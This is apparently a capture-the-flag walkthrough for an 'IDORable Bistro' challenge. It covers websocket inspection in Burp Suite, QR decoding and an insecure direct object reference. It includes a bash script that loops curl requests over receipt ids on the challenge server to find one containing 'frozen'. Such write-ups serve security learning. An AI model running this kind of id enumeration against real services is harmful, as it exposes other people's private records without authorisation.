<img src="../images/IDORableBistroBanner.png"
	alt="IDORable Bistro Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/IDORableBistro.png"
	alt="IDORable Bistro"
	style="display: block; margin: 0 auto"/>
	
Josh asks for our help finding out the name of a gnome asking for frozen sushi. We need to find a receipt first. Rather than wandering aimlessly, we can check the websockets with BurpSuite for the SET_TOKENS message.  This will give us the location of the receipt.

<img src="../images/IDORableBistroWSreceipt.png"
	alt="SET_TOKENS websocket message"
	style="display: block; margin: 0 auto"/>
	
Then we can check our location with the MOVE_USER message.

<img src="../images/IDORableBistroWSMOVE_USER.png"
	alt="MOVE_USER websocket message"
	style="display: block; margin: 0 auto;
	width: 75%; height: auto">

Now that we have the receipt,:

<img src="../images/IDORableBistroReceipt.png"
	alt="MOVE_USER websocket message"
	style="display: block; margin: 0 auto;
	width: 25%; height: auto">

we can read the QR code with a command line tool. After saving just the QR portion of the receipt, I ran:

```
$ zbarimg QRCode.png
```

This gives us a url:

<img src="../images/IDORableBistroURL.png"
	alt="QR Code URL"
	style="display: block; margin: 0 auto"/>

This take us to a receipt verification page

<img src="../images/IDORableReceiptVerification.png"
		alt="Website"
		style="display: block; margin: 0 auto;
		width: 75%; height: auto"/>
		
The source comments reveal a hidden function of the website:

<img src="../images/IDORableBistroSourceComments.png"
		alt="Source Comments"
		style="display: block; margin: 0 auto;
		width: 75%; height: auto"/>
		
Navigating to the sample receipt we see details of the order.

<img src="../images/IDORableBistroDetails.png"
		alt="Details"
		style="display: block; margin: 0 auto;
		width: 50%; height: auto"/>

The hex code would be a lot to brute-foce.  However, examining the request in Burp Suite, we see an additional request is made with the receipt id parameter:

<img src="../images/IDORableBistroIDParameter.png"
		alt="Parameter Request"
		style="display: block; margin: 0 auto;
		width: 50%; height: auto"/>

By changing the parameter we can retrieve addtional receipts:

<img src="../images/IDORableBistroIDParameterManipulation.png"
		alt="Parameter Manipulation"
		style="display: block; margin: 0 auto;
		width: 90%; height: auto"/>
		
It would still be a slog to manually review the receipts, so I wrote a script to help

```
#!/bin/bash

# Define the URL and the text to search for
URL="https://its-idorable.hhc25-ops.com/api/receipt?id="
SEARCH_TEXT="frozen"

# Loop a certain number of times, or indefinitely if needed
for i in {101..999}; do
    echo "Retrieving Recept #$i..."

    # Perform the curl request and store the response in a variable
    RESPONSE=$(curl -s "$URL"$i)

    # Check if the search text is present in the response
    if echo "$RESPONSE" | grep -q "$SEARCH_TEXT"; then
        echo "Found '$SEARCH_TEXT' in the response. Stopping loop."
        echo -n "Full response: "
        echo $RESPONSE | jq
        break # Exit the loop
    else
        echo "Text not found. Retrying..."
    fi
done

echo "Loop finished."
```

Receipt 139 has the name we're looking for.

<img src="../images/IDORableBistroScript.png"
		alt="Parameter Manipulation"
		style="display: block; margin: 0 auto;
		width: 75%; height: auto"/>

<h4 style="text-align: left;"><a href="MailDetective.md" style="text-decoration: none; color: red"</a><< Mail Detective</h4><h4 style="text-align: right;"><a href="DosisNetworkDown.md" style="text-decoration: none; color: green"</a>Dosis Network Down >></h4>

	
